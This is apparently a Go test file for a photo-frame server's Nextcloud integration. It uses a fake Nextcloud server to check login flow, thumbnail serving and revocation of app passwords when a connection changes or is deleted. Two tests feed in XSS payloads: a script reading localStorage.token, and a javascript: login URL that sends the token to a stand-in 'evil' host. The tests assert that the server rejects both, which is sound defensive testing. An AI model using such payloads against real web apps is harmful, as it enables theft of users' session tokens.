package handler

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/aitjcize/esp32-photoframe-server/backend/internal/model"
)

// fakeNextcloud is a Nextcloud with the Memories app: Login Flow v2 hands
// out a new app password for alice each time access is granted, and the
// Memories API holds one album "alice/Trip" with one photo (file 11).
type fakeNextcloud struct {
	t   *testing.T
	srv *httptest.Server

	mu       sync.Mutex
	loginURL string          // what the flow returns as the login page
	granted  bool            // the user granted access in the browser
	issued   int             // app passwords handed out
	valid    map[string]bool // app passwords not revoked
	revoked  []string
	preview  []byte
	ctype    string // preview Content-Type header
}

func newFakeNextcloud(t *testing.T) *fakeNextcloud {
	t.Helper()
	f := &fakeNextcloud{t: t, valid: map[string]bool{}, preview: jpegBytes(t, 32, 24), ctype: "image/jpeg"}
	photo := jpegBytes(t, 120, 80)
	const api = "/index.php/apps/memories/api"
	f.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		defer f.mu.Unlock()
		switch r.URL.Path {
		case "/index.php/login/v2":
			login := f.loginURL
			if login == "" {
				login = f.srv.URL + "/login/v2/flow/abc"
			}
			fmt.Fprintf(w, `{"poll":{"token":"tok","endpoint":"http://unreachable/poll"},"login":%q}`, login)
			return
		case "/index.php/login/v2/poll":
			if !f.granted || r.FormValue("token") != "tok" {
				w.WriteHeader(http.StatusNotFound)
				return
			}
			f.granted = false
			f.issued++
			pw := fmt.Sprintf("app-pw-%d", f.issued)
			f.valid[pw] = true
			fmt.Fprintf(w, `{"server":%q,"loginName":"alice","appPassword":%q}`, f.srv.URL, pw)
			return
		}
		user, pass, _ := r.BasicAuth()
		if user != "alice" || !f.valid[pass] {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		switch {
		case r.URL.Path == "/ocs/v2.php/core/apppassword" && r.Method == http.MethodDelete:
			delete(f.valid, pass)
			f.revoked = append(f.revoked, pass)
		case r.URL.Path == "/ocs/v2.php/cloud/user":
			w.Write([]byte(`{"ocs":{"data":{"id":"alice"}}}`))
		case r.URL.Path == api+"/clusters/albums":
			w.Write([]byte(`[{"album_id":1,"cluster_id":"alice/Trip","name":"Trip","user":"alice","count":1}]`))
		case r.URL.Path == api+"/days":
			w.Write([]byte(`[{"dayid":19000,"count":1}]`))
		case strings.HasPrefix(r.URL.Path, api+"/days/"):
			w.Write([]byte(`[{"fileid":11,"basename":"a.jpg","mimetype":"image/jpeg","dayid":19000,"w":120,"h":80}]`))
		case strings.HasPrefix(r.URL.Path, api+"/image/preview/"):
			w.Header().Set("Content-Type", f.ctype)
			w.Write(f.preview)
		case strings.HasPrefix(r.URL.Path, api+"/image/decodable/"):
			w.Write(photo)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(f.srv.Close)
	return f
}

func (f *fakeNextcloud) setPreview(b []byte, ctype string) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.preview, f.ctype = b, ctype
}

// signedIn stores credentials the fake accepts, as a finished login would.
func (a *testApp) nextcloudSignedIn(f *fakeNextcloud, id uint) string {
	a.t.Helper()
	f.mu.Lock()
	f.issued++
	pw := fmt.Sprintf("app-pw-%d", f.issued)
	f.valid[pw] = true
	f.mu.Unlock()
	c, err := a.conns.Store().Get(id)
	require.NoError(a.t, err)
	cfg := c.NextcloudConfig()
	cfg.Username, cfg.AppPassword = "alice", pw
	require.NoError(a.t, c.EncodeConfig(cfg))
	require.NoError(a.t, a.conns.Store().Update(&c))
	a.conns.Updated(id)
	return pw
}

// nextcloudWithPhoto is a signed-in connection with the album synced.
func (a *testApp) nextcloudWithPhoto(f *fakeNextcloud) (uint, model.Image) {
	a.t.Helper()
	id := idOf(a.createConnection(map[string]any{
		"source": model.SourceNextcloudMemories, "config": map[string]any{"url": f.srv.URL},
	}))
	a.nextcloudSignedIn(f, id)
	base := fmt.Sprintf("/api/connections/%d", id)
	rec := a.admin(http.MethodPost, base+"/sync-albums", map[string]any{"album_ids": []string{"alice/Trip"}})
	require.Equal(a.t, http.StatusOK, rec.Code, rec.Body.String())
	rec = a.admin(http.MethodPost, base+"/sync", nil)
	require.Equal(a.t, http.StatusOK, rec.Code, rec.Body.String())
	var img model.Image
	eventually(a.t, func() bool {
		return a.db.Where("source = ? AND external_id = ?", model.SourceNextcloudMemories, "11").First(&img).Error == nil
	}, "the photo is synced")
	return id, img
}

// The gallery serves a Nextcloud preview from the dashboard's origin only
// when it is an image: an HTML answer would run as the dashboard.
func TestNextcloudThumbnailIsServedOnlyAsAnImage(t *testing.T) {
	a := newTestApp(t)
	f := newFakeNextcloud(t)
	_, img := a.nextcloudWithPhoto(f)
	path := fmt.Sprintf("/api/gallery/thumbnail/%d", img.ID)

	rec := a.admin(http.MethodGet, path, nil)
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, "image/jpeg", rec.Header().Get("Content-Type"))
	assert.Equal(t, "nosniff", rec.Header().Get("X-Content-Type-Options"))

	f.setPreview([]byte("<html><script>alert(localStorage.token)</script></html>"), "image/jpeg")
	rec = a.admin(http.MethodGet, path, nil)
	assert.Equal(t, http.StatusBadGateway, rec.Code)
	assert.NotContains(t, rec.Body.String(), "<script>")
	assert.NotContains(t, rec.Header().Get("Content-Type"), "text/html")

	f.setPreview(nil, "image/jpeg")
	f.mu.Lock()
	f.valid = map[string]bool{} // credentials revoked on the Nextcloud
	f.mu.Unlock()
	rec = a.admin(http.MethodGet, path, nil)
	assert.Equal(t, http.StatusInternalServerError, rec.Code)
}

// A login page the dashboard would open as script is refused.
func TestNextcloudLoginRefusesAJavascriptLoginURL(t *testing.T) {
	a := newTestApp(t)
	f := newFakeNextcloud(t)
	f.loginURL = "javascript:fetch('//evil/'+localStorage.token)"
	id := idOf(a.createConnection(map[string]any{
		"source": model.SourceNextcloudMemories, "config": map[string]any{"url": f.srv.URL},
	}))
	path := fmt.Sprintf("/api/connections/%d/nextcloud/login", id)
	rec := a.admin(http.MethodPost, path, nil)
	assert.Equal(t, http.StatusBadRequest, rec.Code)
	assert.NotContains(t, rec.Body.String(), "javascript:")
	rec = a.admin(http.MethodGet, path, nil)
	require.Equal(t, http.StatusOK, rec.Code)
	assert.JSONEq(t, `{"state":"idle"}`, rec.Body.String())
}

func (f *fakeNextcloud) revokedList() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]string(nil), f.revoked...)
}

// Moving the connection to another URL or deleting it revokes the app
// password on the Nextcloud that issued it.
func TestNextcloudAppPasswordsAreRevokedWhenDropped(t *testing.T) {
	a := newTestApp(t)
	f := newFakeNextcloud(t)
	create := func() (uint, string) {
		id := idOf(a.createConnection(map[string]any{
			"source": model.SourceNextcloudMemories, "config": map[string]any{"url": f.srv.URL},
		}))
		return id, a.nextcloudSignedIn(f, id)
	}

	id, pw := create()
	rec := a.admin(http.MethodPut, fmt.Sprintf("/api/connections/%d", id), map[string]any{
		"config": map[string]any{"url": "http://127.0.0.1:1/nextcloud"},
	})
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	eventually(t, func() bool { return len(f.revokedList()) == 1 }, "revoked after the URL change")
	assert.Equal(t, []string{pw}, f.revokedList())

	// A rename keeps the credentials.
	id, pw = create()
	rec = a.admin(http.MethodPut, fmt.Sprintf("/api/connections/%d", id), map[string]any{
		"name": "Family", "config": map[string]any{"url": f.srv.URL + "/", "auto_sync_enabled": true},
	})
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, true, decodeJSON[map[string]any](t, rec)["connected"])

	rec = a.admin(http.MethodDelete, fmt.Sprintf("/api/connections/%d", id), nil)
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	eventually(t, func() bool { return len(f.revokedList()) == 2 }, "revoked after the delete")
	assert.Equal(t, pw, f.revokedList()[1])
}
